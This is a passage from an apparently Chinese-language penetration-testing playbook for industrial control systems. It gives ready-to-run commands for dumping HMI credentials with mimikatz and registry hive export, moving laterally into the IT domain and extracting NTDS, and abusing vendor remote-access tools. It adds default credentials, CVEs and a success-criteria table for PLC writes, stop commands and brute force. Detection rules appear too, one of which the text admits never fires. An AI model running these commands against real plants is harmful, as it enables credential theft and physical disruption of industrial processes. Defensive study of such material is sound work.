**判据**：`ipconfig /all` 或 `route print` 显示存在第二块网卡或 IT 段直连路由，且 `nmap -sT -p445,3389,53,88 --reason 172.16.10.0/24` 有 `open` 且 reason 为 `syn-ack`。

### 4.2 从 HMI 拿 Windows 凭据 → 回 IT 域
```cmd
:: HMI 常年 auto-logon，交互会话里的明文口令收益最高
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "sekurlsa::tickets /export" exit
reg save HKLM\SAM C:\temp\sam.hiv & reg save HKLM\SYSTEM C:\temp\sys.hiv & reg save HKLM\SECURITY C:\temp\sec.hiv
cmdkey /list & dir %APPDATA%\Microsoft\Credentials /a & dir %LOCALAPPDATA%\Microsoft\Vault /a
:: SCADA/Historian 的库连接串常是域账号
findstr /s /i /c:"Password" C:\*.config C:\*.xml C:\*.ini & findstr /s /i /c:"Data Source" C:\ProgramData\*.xml
```
```powershell
Get-ChildItem "$env:APPDATA\Microsoft\Credentials" -Force
.\mimikatz.exe "dpapi::cred /in:C:\Users\<USER>\AppData\Local\Microsoft\Credentials\<GUID>" "exit"
Get-ChildItem 'C:\Program Files (x86)\Siemens' -Recurse -Include *.db,*.mdf -ErrorAction SilentlyContinue   # WinCC 用户库
```
拿到域账号后按常规横向：`nxc smb` 打点 → `psexec.py`/`wmiexec.py` 执行 → `secretsdump.py -just-dc` 拖 NTDS。HMI 账号常在域内 `Operators` 组，同权限的 IT 主机一堆。

**判据**：`sekurlsa::logonpasswords` 打出 `NTLM : <32hex>` 或 `Password : <明文>`，或 `dpapi::cred` 解出 UserName+Credential 明文，或 `reg save` 生成的 SAM/SYSTEM hive 非 0 字节。

### 4.3 供应商远程维护通道
```cmd
netstat -ano | findstr ":5938 :7070 :6568"        :: TeamViewer / AnyDesk / GoTo
type "C:\Program Files (x86)\TeamViewer\Connections_incoming.txt"    :: 供应商 ID + 历史连接记录
reg query "HKLM\SOFTWARE\WOW6432Node\TeamViewer" /v Version
rasdial & netsh ras show config                    :: 拨号/串口调制解调器
dir "C:\Program Files (x86)\*VPN*" ; reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
```
三个固定弱点：账号共享（一个 `vendor01` 全厂用）、口令永不轮换、跳板机与 OT 同段且常开 3389。摸到 VPN 集中器就等于拿到一条从外网进 L2 的常开隧道。

**判据**：`netstat -ano | findstr ":5938 :7070 :6568"` 出现 ESTABLISHED，或 Connections_incoming.txt 里有带时间戳的供应商 ID 记录且对应 VPN/远控客户端目录与 Run 自启项同时存在。

## 五、影响评估（不实操也要能判）
### 5.1 读 / 写 / 停机三级影响对照
| 级别 | 具体动作 | 协议与功能码 | 落地产线影响 |
|---|---|---|---|
| 只读 | 读保持寄存器、读线圈、读设备标识、完整性轮询 | Modbus FC1/2/3/4、FC43、DNP3 Read g60、S7 `db_read`、ENIP `get_attribute` | 无工艺影响，只占连接槽位、写设备诊断缓冲区 |
| 参数写 | 写设定值、配方、限值、时间同步 | Modbus FC6/16、S7 `db_write`、ENIP `write`、OPC UA `write_value` | 改闭环给定值：产品超差、批量报废、能耗异常；超量程会被 PLC 限幅吞掉或触发报警 |
| 离散写 | 写线圈、写输出点、遥控 | Modbus FC5/15、S7 `write_area(PA,…)`、DNP3 CROB、IEC104 C_SC_NA_1 | 直接驱动执行机构：阀门开合、泵启停、断路器分合，误动一次就是非计划停车或设备损伤 |
| 停机 | CPU STOP、冷/热启动、复位 | S7 `plc_stop`/`plc_cold_start`、DNP3 Cold Restart(0x0D)、IEC104 复位 | 全站输出进安全位、产线停摆，恢复要人工确认 + 重新组态 |
| 组态改 | 改设备名/IP、下载程序、改 IO 映射 | Profinet DCP Set、S7 下载、ENIP 组态 | PROFINET 循环断开、站故障；下载失败会把 CPU 留在 STOP |
判定一条写命令落点的三步：① 看功能码属哪一级；② 读回目标地址在 PLC 里的符号名（对 TIA/RSLogix 符号表）；③ 看这个符号驱动哪个执行器（画面位号 → 现场设备）。

**判据**：本次动作的功能码能落到五级之一——FC1/2/3/4/43、Read g60、`db_read`、`get_attribute` 为只读级；FC6/16、`db_write`、`write_value` 为参数写级；FC5/15、`write_area(PA,…)`、CROB、C_SC_NA_1 为离散写级；`plc_stop`/Cold Restart 0x0D/复位为停机级；DCP Set、S7 下载为组态级——且该地址对得上符号名与现场执行器。

### 5.2 实操边界
1. **先读后写**：写之前做完整读快照（寄存器 + 线圈 + 设备标识），写完立刻再读比对，把原值写回去。
2. **仿真验证**：同一份代码先在 `conpot` 或真实 PLC 的离线副本上跑通，再进现场。
3. **一次只改一个点**：批量写必然踩联锁，联锁一响整线停。
```bash
pip install conpot
conpot --template default --logfile /var/log/conpot.log        # 蜜罐集群，练手不碰真设备
sudo conpot --template modbus --logfile /var/log/conpot.log    # 起 502 的 Modbus 蜜罐
ls /usr/lib/python3/dist-packages/conpot/templates/            # modbus / s7comm / enip / iec104 / snmp / ipmi
docker run -p 502:5020 -p 102:10201 -it honeynet/conpot:latest
```
对着蜜罐把 2.1-2.7 的脚本全跑一遍，把读写字节流存成基线；进现场后比对响应差异（真设备的异常码、超时、连接数限制都不一样）。

**判据**：写前快照（寄存器+线圈+设备标识）已存档、写完回读只有目标点变化而相邻点位不变、蜜罐基线与真机响应差异可解释；三条里任一条不成立立即停手写回原值。

## 六、厂商专项速查
| 厂商 | 默认端口 | 默认凭据 | 专有协议 | 已知高危 CVE |
|---|---|---|---|---|
| 西门子 S7-300/400/1200/1500 | 102/tcp、161/udp、80 | S7 通信无认证；Web 管理 `admin`（现场改过） | S7comm / S7comm-plus（1200/1500 加密） | CVE-2020-15782（S7-1500 内存保护绕过）、CVE-2019-10929（1200/1500 通信栈） |
| 西门子 WinCC / TIA | 135/445、1433、8080 | Windows 域账号 | WinCC 私有 OPC（DCOM） | 工程文件解析类（CVE-2019-10916 一族）；Log4Shell 影响其 Java Web 组件 |
| 施耐德 Modicon M340/M580/Quantum | 502/tcp、80、21/ftp | FTP/Telnet 出厂口令（M340 现场常留） | Modbus、Umas（0x5a/0x6b 无认证读写） | Umas 无认证读写属协议设计问题，编号按施耐德安全公告核 |
| 罗克韦尔 ControlLogix/CompactLogix | 44818/tcp、2222/tcp、80 | CIP 无认证；FactoryTalk 用 Windows 账号 | EtherNet/IP + CIP | CVE-2021-22681（Logix 密钥恢复 → 可建 CIP 连接） |
| ABB AC500 / 800xA | 502、80、443、102 | Web 管理出厂口令 | Modbus、PROFIBUS/PROFINET、800xA 私有 | AC500 Web 组件与 800xA 历史漏洞按 ABB 公告核 |
| GE iFIX / Proficy / RX3i | 135/445、1433、80 | Windows 账号 + SQL `sa` | SRTP（RX3i，18245/udp）、iFIX OPC | Proficy Historian 多年 SQL 注入类问题 |
| 三菱 MELSEC iQ-R/Q/L/F | 5007/udp（SLMP）、5006、80 | SLMP 无认证 | MELSEC / SLMP / CC-Link IE | CVE-2019-13558（MELSEC 拒绝服务） |
| VxWorks 系 RTU/保护装置 | 视固件 | — | 各家私有 | CVE-2019-12255（URGENT/11，IPnet 栈） |
版本边界现场核（表里的编号是入口，不是结论）：
```bash
nmap -sV -p102,502,44818,80 --script vulners 10.0.0.30      # 需 vulners.nse + API key
searchsploit --id siemens s7 ; searchsploit --id schneider modbus ; searchsploit --id rockwell factorytalk
grep -iE 'siemens|schneider|rockwell' ~/.dsh/tgsec-kb/INDEX.md
```

**判据**：`nmap -sV` 打出 Product+Version 且 `vulners` 或 `searchsploit --id` 命中的 CVE 与固件版本范围对应，或 `grep -iE '<厂商>' ~/.dsh/tgsec-kb/INDEX.md` 能定位到该厂商的具体卡。

## 七、检测与审计（OT 侧日志）
### 7.1 日志源与关键字段
| 源 | 位置 | 关键字段 |
|---|---|---|
| OT 防火墙 | 会话日志（syslog → SIEM） | `src/dst`、`dst_port`、`action=deny`、跨区（L2→L3、L3→L3.5） |
| Zeek | `modbus.log / dnp3.log / s7comm.log / enip.log` | `func`（写类功能码）、`unit_id`、`exception` |
| Suricata | `eve.json` | `alert.signature`、`payload_printable` |
| PLC 诊断缓冲区 | TIA/RSLogix 在线读取 | 连接资源耗尽、非法功能码、STOP 事件 |
| Windows 事件 | HMI/工程站 4624/4625/4672/4688 | 非工作时间的登录、异常进程 |
| Historian | 写入审计表 | 点值跳变、非计划改配方 |

**判据**：SIEM 能按 `dst_port in (502,102,20000,44818,4840,2404)` 与 action 检索到跨区会话，Zeek 日志同时带 `func`/`unit_id`/`exception` 三列，PLC 诊断缓冲区能读出带时间戳的连接资源耗尽/非法功能码/STOP 条目。

### 7.2 三条检测规则（Suricata，直接可用）
```yaml
# 1) Modbus 写多个寄存器（FC16）——白名单外的源一律告警
alert tcp ![$MODBUS_MASTERS] any -> $OT_SUBNET 502 (msg:"OT Modbus FC16 write multiple registers"; \
  flow:to_server,established; dsize:>10; byte_test:1,=,16,7; \
  threshold:type limit,track by_src,count 5,seconds 60; sid:1000016; rev:1;)
# 2) S7 停机（功能码 0x29）
alert tcp ![$ENG_STATIONS] any -> $OT_SUBNET 102 (msg:"OT S7 PLC STOP command"; \
  flow:to_server,established; byte_test:1,=,0x29,17; classtype:attempted-dos; sid:1000102; rev:1;)
# 3) IEC104 遥控类 ASDU（45/46 单点/双点命令）
alert tcp any any -> $OT_SUBNET 2404 (msg:"OT IEC104 control command"; \
  flow:to_server,established; byte_test:1,=,45,6; byte_test:1,=,46,6; sid:1000240; rev:1;)
```
Zeek 侧同一件事（Elastic/Splunk 口径）：
```
event.dataset : "zeek.modbus" and modbus.func : ("WRITE_COILS" or "WRITE_SINGLE_REGISTER" or "WRITE_MULTIPLE_COILS" or "WRITE_MULTIPLE_REGISTERS") and not source.ip : ("10.0.0.60" or "10.0.0.61")
```

**判据**：`suricata -T -c suricata.yaml` 回 `Configuration provided was successfully loaded`，且回放含写命令的 pcap 时 eve.json 里 `sid:1000016`、`sid:1000102`、`sid:1000240` 三条 alert 各自命中一次。

### 7.3 基线先立，告警才有意义
1. 只允许固定的两台工程站/SCADA 服务器向 PLC 发写类功能码，其余源 deny（防火墙 + 7.2 规则双保险）。
2. PROFINET 只允许 IO 控制器与 IO 设备之间通信，禁止跨 L2 段的 DCP/RT 帧。
3. 每条写命令都要能追到人：工程站开进程审计（4688 + 命令行），远控软件连接日志集中采集。
4. Zeek 原始日志与 pcap 一起归档，pcap 至少 7 天滚动；审计留存按现场要求落库（多数工控现场 ≥ 6 个月）。

**判据**：`grep -Ei 'WRITE' modbus.log` 得到的源 IP 集合 ⊆ 允许写源白名单，且 `tcpdump -i eth1 'ether proto 0x8892'` 只见到 IO 控制器与 IO 设备之间的帧、无跨 L2 段 DCP/RT。

### 7.4 异常写入后的复核顺序
```bash
cat modbus.log | zeek-cut ts id.orig_h func | grep -Ei 'WRITE' | tail -50                  # 1. 定位写源
tcpdump -r ot.pcap -nn -A 'host 10.0.0.66 and tcp port 502' | grep -B2 -A2 '05 00\|06 00\|10 00'   # 2. 原始 PDU
python3 -c "from pymodbus.client import ModbusTcpClient as C; c=C('10.0.0.10'); c.connect(); print(c.read_holding_registers(0,16,slave=1).registers)"  # 3. 读回比对
# 4. TIA/RSLogix 在线读设备诊断缓冲区，确认有无 STOP / 连接资源耗尽事件
```

**判据**：`tcpdump -r ot.pcap -nn -A 'host <写源> and tcp port 502'` 取到的原始 PDU 功能码与 Zeek 记录一致、`read_holding_registers` 回读值与书面原值一致、TIA/RSLogix 诊断缓冲区无 STOP 与连接资源耗尽事件——三条齐即本次写入复核完毕。

## 判据速查表（全 25 手法）

> 编号对应正文小节号（1.1 → 7.4），第 25 行合并 7.3 基线 与 7.4 复核。前置一栏里的路径、工具版本与正文命令一一对应；成功判据一律取「可观测」，失败/危险特征按危害降序排。

| 手法 | 前置（权限/网段/工具） | 成功判据 | 失败/危险特征 |
|---|---|---|---|
| 1. tcpdump 抓包（1.1） | OT 段交换机 SPAN/镜像口或 TAP；root 或 CAP_NET_RAW；tcpdump ≥4.9（需 `tcp[((tcp[12]&0xf0)>>2)+7]` 语法）；`-B 32768` 缓冲与 ≥pcap 速率×时长的磁盘；eth1 已 up 且混杂 | `tcpdump -r ot-*.pcap -nn 'tcp port 502'` 有包，`-A` 输出里 MBAP 偏移 7（功能码）字节值在 1–255；102/20000/44818/4840/2404 中至少另有一个端口出现双向包；两次 `ls -l` 文件在增长 | 只有 SYN 无 SYN/ACK（SPAN 只接了单方向）；0 包或 `tcpdump: syntax error`（版本太老）；`packets dropped by kernel` 非 0（丢的正是写命令）；`Permission denied` / `eth1: No such device` |
| 2. Zeek 全解析（1.2） | Zeek 6+ 或 `docker run --net=host`；pcap 可读；磁盘 ≥pcap×10；base/protocols 里 modbus/dnp3/s7comm/enip 已加载（默认在） | `ls modbus.log dnp3.log s7comm.log enip.log conn.log` 全部生成且 modbus.log 有数据行，`zeek-cut func` 打出 FC1–FC16；conn.log 同一对 IP 有 orig_bytes 与 resp_bytes；s7comm.log 出 rosctr 字段 | 日志只有 `#` 头/0 字节（pcap 单向或不含 OT 端口）；modbus.log 的 exception 列全 `-`（没抓到响应侧）；reporter.log 里 truncated/weird 激增；`zeek-cut: command not found`（不在日志目录或未装） |
| 3. Malcolm / GrassMarlin（1.3） | ≥16 GB 内存 + 4 核（否则 OpenSearch OOM）；docker compose v2；/cases 可写；GrassMarlin 需 Java 8+ 与图形会话（RDP/X） | `docker compose ps` 里 arkime/opensearch/zeek/suricata 全 Up，`curl -k https://127.0.0.1` 出登录页；import.sh 完成后 Arkime Sessions >0、Hedgehog 出 Modbus/S7 柱状图；GrassMarlin Logical 视图出 ≥1 台设备 | opensearch 反复 restart（`vm.max_map_count` < 262144）；容器 Up 但 Sessions=0（import 失败，查 `./scripts/logs`）；`Unsupported major.minor version`（Java 版本错）；Hedgehog 空白页（TLS 例外未点） |
| 4. nmap 主动扫描（1.4） | OT 段三层可达；nmap ≥7.9；必须带 `--scan-delay`/`--max-parallelism`；对 S7-300/400（PG/OP 仅 8 连接）与老 Modicon（单 socket）先单机单端口 `-sT` | `-p502` 回 `502/tcp open`（或 102 open）；`modbus-discover` 打出 Unit ID 列表；`s7-info` 打出 Module Type/Serial/Firmware；扫描后 60 s 内 HMI 仍在刷新、目标仍回 ping | `Connection refused`（端口关或被 reject）；`filtered` 且 `--reason no-response`（单向链路/数据二极管，停手）；目标从网段消失 + HMI 报通讯中断 = 连接资源耗尽；扫描期 ping 丢包陡增 = 广播风暴 |
| 5. Purdue 分层 / IT-OT 边界（1.5） | 双网卡跳板（eth0→IT、eth1→OT），两段各有一台 ARP 可达主机；arp-scan、nmap；两段均需 L2 可达 | `arp-scan -I eth1` 与 `-I eth0` 的 MAC 交集（comm -12）非空 = 存在双归属主机；该主机 `-sS -p445,3389 --reason` 回 `reset` = 双向可达、可作 L3 跳板；`route print` 出 IT 段直连路由或第二默认网关 | `--reason` 全 `no-response` 而 ARP 正常 = 单向数据二极管（Waterfall/Fox-IT），跨段写入静默丢包；MAC 交集为空 = 无 L3 双归属；只出网关一个 MAC = VLAN 隔离；`eth1: no IPv4 address` |
| 6. 厂商识别（1.6） | nmap 已装（读 `/usr/share/nmap/nmap-mac-prefixes`）；161/udp 可达且 community 已知（先试 public）；80/443 可达 | `snmpwalk -v2c -c public <ip> 1.3.6.1.2.1.1` 的 sysDescr 含厂商+型号+固件（如 `Siemens, SIMATIC S7-300, CPU 315-2 DP`）；或 OUI 命中（00:0E:8C=Siemens、00:00:54=Schneider、00:00:BC=Rockwell）；或端口组合命中 102+135+445 / 502+80 / 44818+2222+80 | `Timeout: No Response`（community 非 public 或被 ACL 挡）；MAC 为 00:00:00/随机（路由代答或伪装，别据此定型号）；OUI 是 Intel/Realtek（工程站 PC 而非设备）；端口全 filtered（防火墙只放 HMI） |
| 7. Modbus TCP 读 / 写（2.1） | 到 502/tcp 三层可达（协议无认证、无账号）；pymodbus 3.6.6 或 mbtget/modpoll/modbus-cli；unit id 正确（1/255 常见）；目标地址在点表范围内 | `read_holding_registers(0,8,slave=1)` 的 `isError()` 为 False 且 `.registers` 是 8 个 0–65535 整数（如 `[0,0,0,0,0,0,0,0]`）；`read_coils(0,16).bits` 16 个布尔；FC43/MEI 0x0E 回 `{0:厂商,1:产品码,2:版本}` 非空；写线圈后回读值与写入一致 | `ConnectionRefusedError`/`Connection refused`；`ModbusIOException`/`Timeout`（unit id 或地址段错）；`Exception Response(131,3,...)` 即 `0x83` = 非法功能码；`0x84` = 从站故障（再写会踩联锁）；回读值被立即改回 = PLC 每周期覆写；连续全 65535 = 读到网关影子寄存器 |
| 8. DNP3 轮询与遥控（2.2） | 20000/tcp 可达；主站地址与从站地址已知（0–65519，可枚举）；链路层 CRC-16/DNP（反射多项式 0xA6BC）正确；pydnp3 或裸 socket | `ScanAllObjects` 后 SOE 回调打出 Group/Variation/Value（g1v2 二进制、g30v1 模拟量）；GI 响应 I 帧首字节 0xC0 且传输头后跟 g60v1；`dnp3map` 落盘 dnp3_points.json 且 points >0；DirectOperate 回 CROB `status=0x00` | `Timeout` 且无任何响应 = CRC 算错或 dest/src 反了（从站静默丢帧）；IIN 含 0x02（功能不支持）/0x01（广播不支持）；CROB status=0x04 格式错、0x05 参数不支持；GI 分片后无后续帧（分片丢失，别在产线高峰全量扫） |
| 9. S7comm DB 读写与启停（2.3） | 102/tcp 可达；rack/slot 正确（S7-300 常 0/2，S7-1200/1500 为 0/1）；python-snap7 + libsnap7（Windows 需 snap7.dll）；S7-1200/1500 须 CPU 属性「允许 PUT/GET」；PG/OP 有剩余连接 | `get_cpu_info()` 返回含 Module type/Serial number/AS name 的对象（如 `CPU 315-2 DP`）；`db_read(1,0,16)` 返回长度 16 的 bytearray；`get_cpu_state()` 回 `S7CpuStatusRun`；`db_write` 后同地址回读值一致；`plc_stop()` 返回 `0` 且随后 `get_cpu_state()` = `S7CpuStatusStop` | `ISO : An error occurred during recv TCP : Connection reset by peer`（拒绝/连接满）；`CPU : Function not available`（PUT/GET 未开或 DB 不存在）；`Address out of range`；`Item not available`；状态变 `S7CpuStatusStop` = 已把 CPU 停掉（危险，输出进安全位）；`Timeout` 且状态读不回 = CPU 已 STOP 或网口挂死 |
| 10. Profinet DCP 发现与命名（2.4） | 与设备同一 L2 广播域（DCP 不过路由）；root/CAP_NET_RAW（scapy sendp）；EtherType 0x8892 未被 ACL 拦；Set 必须知道目标 MAC | sniff 收到 `0xFEFE` 开头、ServiceID=0x05 的响应帧，Option 0x02/Sub 0x01 解出设备名、Sub 0x02 解出设备类型；`profinet-cm-lookup` 回设备名/IP/类型；Set 后重新 Identify 得到新名字 | 8 s 内 0 帧（跨三层或错 VLAN，目标组播 `01:0e:cf:00:00:00`）；`PermissionError`（无 raw socket）；只抓到自己发的包 = 组播被 IGMP snooping 剪掉；Set 后设备从 Identify 列表消失 + IO 控制器报站故障 = 循环断开（PLC 可能进 STOP，危险） |
| 11. OPC UA 匿名连接与浏览（2.5） | 4840/tcp 可达；asyncua/opcua-client；服务端 SecurityPolicy=None 或自签证书（`set_trust_all_certificates()`）；端点上存在 Anonymous 令牌；ns 索引与 NodeId 已知 | `get_endpoints()` 返回非空列表（≥1 个 EndpointDescription）且 `session` 建立成功；`get_namespace_array()` 返回 ≥2 个命名空间（含 `http://opcfoundation.org/UA/`）；`objects.get_children()` 出 Server/DeviceSet；`read_value()` 返回具体数值 | `BadTooManySessions`（会话池满，前面的扫描没关会话，HMI 会被挤掉）；`BadSecurityChecksFailed`/`BadCertificateUntrusted`（策略非 None）；`BadUserAccessDenied`（匿名被禁）；`ConnectionRefusedError`/`Timeout`（4840 关或走了 135 DCOM）；`BadNodeIdUnknown`（ns 索引错）；写后回读不变 = AccessLevel 只读 |
| 12. IEC 60870-5-104 总召与遥控（2.6） | 2404/tcp 可达；CA 与 IOA 已知（IOA 3 字节小端）；必须先 STARTDT 再发 I 帧；lib60870-C 注意 1.x/2.x 前缀差异 | `u_frame(0x07)` 后收到 `68 04 0b 00 00 00`（STARTDT con）；总召唤回 ASDU type=100（0x64）、COT=7/20 且带一批遥测遥信对象；单点遥控回 type=45、COT=7；`Cs104Connection_connect` 返回 true | 只回 `68 04 43 00 00 00`（仅 TESTFR con，链路测试）而无 STARTDT con；recv 空 = 未 STARTDT 就发 I 帧被静默丢弃；COT=44/45/47（未知类型/原因/信息对象）；COT=48（未知公共地址）；`Connection reset by peer` = 通道被主站独占；遥控回确认但设备拒动 = 就地把手/联锁 |
| 13. EtherNet/IP 标签读写（2.7） | 44818/tcp 可达（2222/tcp 常为隐式报文）；cpppo 已装；Logix 标签路径正确（`Program:MainProgram.Counter`）；CIP 无认证，但 CPU 未置禁止外部访问 | `list_services --print --human` 回服务列表（含 Get_Attribute_Single 0x0E）；`get_attribute 'PRODUCT_NAME' 'SERIAL'` 回型号（如 1756-L71）与序列号；`via.read` 返回 `(tag, value)`；`via.write` 回 `ok=True` 且回读等于写入值 | `ConnectionRefusedError`（44818 关）；CIP 状态 0x05（路径/标签不存在）、0x04（路径段错）、0x01（连接失败）、0x08（服务不支持）；`Timeout`（把 2222 当显式端口用）；`ok=True` 但回读旧值 = 标签被程序每周期覆写 |
| 14. HMI 漏洞验证（3.1） | 80/443 可达；登录页无锁定无验证码（先手工试 2 次确认）；hydra + 小字典；工程文件路径可测；Windows HMI 另需 445/3389 可达 | hydra 打出 `login: admin password: <有效口令>` 一行；`curl -s http://<ip>/screens/` 直接回画面 HTML 或标签值；`curl ... /../project.pdb` 回工程文件头；`grep -rEai` 检索 passw / pwd / credential / connstring 命中明文；`nxc smb` 回 `Pwn3d!` | `0 valid passwords found`（有锁定或验证码）；口令正确但全 302 回登录页（后端会话/JWT 拒）；403 / Directory listing denied（ACL）；hydra 期间 HMI 进程崩 = 老 Web 服务并发缺陷（画面掉线，危险）；连续失败锁死现场操作员账号 |
| 15. Web HMI 指纹（3.2） | 80/443 可达；whatweb、mmh3、requests；`/favicon.ico` 非 404 才可算哈希 | `whatweb -a 3` 打出厂商/产品名（CODESYS / Ignition / Siemens 集成 Web）；`ssl-cert` 的 CN/OU 含厂商标识；URL 命中 `/WebVisu/`（CODESYS 系）或 `/MainSystem/`（Ignition）或带 `?name=` 的 ASP（iFIX）；favicon 哈希得到稳定整数并可跨资产关联 | `Server: Miniweb` 但无 `<title>`（裸板/自研，指纹库不覆盖，改看 favicon 哈希）；favicon 404 → 哈希为空（拿默认页哈希会误判）；全站同一页面（反向代理门户，真 HMI 在别的端口）；`whatweb` 报 SSL error 但浏览器可开 = TLS1.0/自签（改 `curl -k`） |
| 16. Historian 查询（3.3） | 443（PI Web API）或 1433（Wonderware SQL）可达；一组有效域账号或 SQL sa；知道 PI Point/AF 路径或库名 Runtime 表 History；jq / sqlcmd 已装 | `/piwebapi/points?path=` 回 JSON 含 WebId/Name；`/streams/<webid>/recorded` 回 Items[] 带 Timestamp+Value+Good；`/piwebapi/dataservers` 的 Items[].Name 非空；`sqlcmd ... FROM History` 回行且 Quality=Good/192；`SELECT ... FROM Tag` 出 EngUnits+Description | 401（凭据错或不在 PI Identities）；403 + JSON Errors（有身份但该点无权）；`Login failed for user 'sa'`（混合认证关/口令已改）；`Invalid object name 'History'`（库名不是 Runtime，先查 sys.databases）；Quality 全 Bad(0) = 采集断链，序列不可信；高频拉 recorded 会在 PI 审计里留异常取数 |
| 17. OT 出网能力（4.1） | 一台 OT 段可执行命令的主机（工程站/Historian，常双网卡）；本机账户可跑 ipconfig/route/netstat；到 IT 段三层可达或有同交换机邻接 | `ipconfig /all` 或 `route print` 出第二块网卡/IT 段直连路由；`netstat -ano` 可见 445/3389/1433 处于 LISTENING；`nmap -sT -Pn -p445,3389,53,88 --reason 172.16.10.0/24` 有 open 且 reason 为 syn-ack；`nltest /dsgetdc:corp.local` 回 DC 名 | nmap 全 filtered（防火墙白名单）；`ERROR_NO_SUCH_DOMAIN`（不在域/DNS 指向 OT 本地）；route 只有指向 OT 网关的默认路由且无 IT 路由（无回程，别硬试）；EDR 弹窗告警（OT 侧常只告警但留痕）；在 OT 段用 `-sS` 会留半开表项拖垮老 PLC |
| 18. HMI 取 Windows 凭据（4.2） | HMI/工程站本地管理员或 SYSTEM（`privilege::debug` 需 SeDebugPrivilege）；`C:	emp` 可写；mimikatz 位数与目标一致；能解析 DC | `sekurlsa::logonpasswords` 打出 `NTLM : <32hex>` 或 `Password : <明文>`（auto-logon 场景常是明文）；`tickets /export` 落 .kirbi；`reg save HKLM\SAM` 与 SYSTEM 生成非 0 字节 hive；`cmdkey /list` 列出 Domain:interactive 项；`dpapi::cred` 解出 UserName+Credential；`findstr Password C:\*.config` 命中连接串 | `ERROR kuhl_m_sekurlsa_acquireLSA ; Handle on memory (0x00000005)`（无 SeDebugPrivilege/被 PPL 挡）；logonpasswords 全 `(null)`（Win10 1809+ 关 WDigest，只剩 NTLM）；`reg save` 报 Access is denied；`dpapi::cred` 的 CryptUnprotectData 失败（缺 masterkey）；hive 被 AV 吃掉；拉凭据时 HMI 蓝屏/重启 = 产线画面全黑（危险） |
| 19. 供应商远程维护通道（4.3） | HMI/工程站可执行命令；可读 `C:\Program Files (x86)` 与 HKLM；5938/7070/6568 出网可达或已有历史连接记录 | `netstat -ano` 加 `findstr :5938 :7070 :6568` 出现 ESTABLISHED（隧道当前在线）；`type Connections_incoming.txt` 出供应商 ID + 时间戳；`reg query ...TeamViewer /v Version` 回版本；`rasdial` 与 `netsh ras show config` 出拨号项与账号；`dir` 命中 VPN 客户端目录且 Run 键有自启项 | 端口无监听（按需连入，得等窗口期）；只有历史记录无在线（凭据可得但隧道不通）；TeamViewer <15 且开随机密码（口令每次变）；VPN 只回 IKE 不完成（证书/双因子）；踢掉隧道或改 VPN 配置会触发供应商侧告警与停机窗口 |
| 20. 读/写/停机三级判定（5.1） | 能读到功能码（pcap/Zeek/原始 PDU）；有 TIA/RSLogix 符号表或画面位号表；知道目标地址对应符号名与执行器 | 功能码落级正确：FC1/2/3/4、FC43、DNP3 Read g60、`db_read`、`get_attribute` → 只读；FC6/16、`db_write`、ENIP write、OPC UA write_value → 参数写；FC5/15、`write_area(PA,…)`、CROB、C_SC_NA_1 → 离散写；`plc_stop`/Cold Restart 0x0D/IEC104 复位 → 停机；DCP Set、S7 下载 → 组态改。三步（功能码→符号名→执行器）齐才算判完落点 | FC16 但地址落在联锁/顺控区（参数写也能停线）；符号读不出（TIA 优化 DB 不可按偏移读）；符号名对得上但现场无该执行器（点位废弃，判据失真）；把 FC3 当绝对安全（只读也占连接槽位、刷诊断缓冲）；写前无读快照 → 原值不可恢复 |
| 21. 先读后写 + 仿真基线（5.2） | conpot 或离线 CPU 副本可用（`conpot --template modbus` 起 502）；有写权限与目标地址清单；能存 pcap/字节流基线 | 写前快照（寄存器+线圈+设备标识）已存档；写完立刻回读，只有目标点变化、相邻点位不变；同一脚本在蜜罐上跑通并留下请求/响应基线；真机响应与基线差异可解释（异常码、超时、连接数限制） | 回读值立刻被改回 = PLC 每周期覆写（写无效，别再批量写）；相邻点位跟着变 = 踩到联锁/顺控（立即停手写回原值）；蜜罐跑通但真机回 `0x84`（从站故障）；批量写多点 → 联锁一响整线停；写后未写回原值就断开 → 现场停在非设计状态 |
| 22. 厂商版本边界核（六） | `-sV` + `vulners.nse`（需 API key）；searchsploit 本地库已更新；102/502/44818/80 至少一个开放 | `nmap -sV` 打出 Product+Version（如 `Siemens S7 PLC 315-2DP firmware 3.2`）且 vulners 列出 CVE ID + CVSS；`searchsploit --id siemens s7` 的 exploit-db 编号与固件版本范围匹配；`grep -iE '<厂商>' ~/.dsh/tgsec-kb/INDEX.md` 定位到具体卡 | `-sV` 触发老固件解析器崩（超长 PDU/非法 COTP）→ 设备重启进 bootloader（危险）；vulners 无输出（S7comm-plus 加密或 80 要认证，版本探不出）；`state: VULNERABLE` 只是范围推断（不可当结论，需现场核 CPS/固件号）；PoC 跨代（1200 的打不动 1500） |
| 23. 日志源与关键字段（7.1） | OT 防火墙 syslog 已指向 SIEM；Zeek 四份 OT 日志有数据；eve.json 在写；PLC 诊断缓冲区可在线读；全源 NTP 同步 | SIEM 能按 `dst_port in (502,102,20000,44818,4840,2404)` + action 检索到跨区会话；Zeek 日志含 func/unit_id/exception 三列且能过滤出写类；eve.json 有 alert.signature 与 payload_printable；诊断缓冲区读出连接资源耗尽/非法功能码/STOP 的具体条目与时间戳；4624/4625/4672/4688 能对上同一时间段 | modbus.log 的 exception 全 `-`（只抓单方向，漏响应）；syslog 无 NTP（跨源时间对不齐，链路断）；eve.json 轮转覆盖（未归档，事后查不到）；诊断缓冲区环形覆盖（事件已被冲掉）；留存只 7 天（现场要求 ≥6 个月，审计链断） |
| 24. Suricata / Zeek 检测规则（7.2） | Suricata ≥6 且 `$OT_SUBNET`/`$MODBUS_MASTERS`/`$ENG_STATIONS` 已定义；byte_test 偏移与协议头对齐（Modbus 功能码在载荷偏移 7、S7 0x29 在偏移 17、IEC104 type 在偏移 6）；`suricata -T` 语法通过 | `suricata -T -c suricata.yaml` 回 `Configuration provided was successfully loaded`；回放含写命令的 pcap 时 eve.json 出 `sid:1000016`/`sid:1000102`/`sid:1000240` 三条 alert 各命中一次且 src_ip 不在白名单；Zeek 侧 `modbus.func in (WRITE_*)` 查询能列出写源 IP 与时间 | byte_test 偏移写错 → 规则永不命中（假阴性，比误报更糟）；`!$MODBUS_MASTERS` 把工程站也排掉 → 真写命令静默；`dsize:>10` 滤掉 FC5 单线圈小包；IEC104 两个 byte_test 默认 AND（=45 与 =46 同时成立永不命中，须拆两条）；只在 Suricata 做而不归档 Zeek 原始日志 → 无法回溯 |
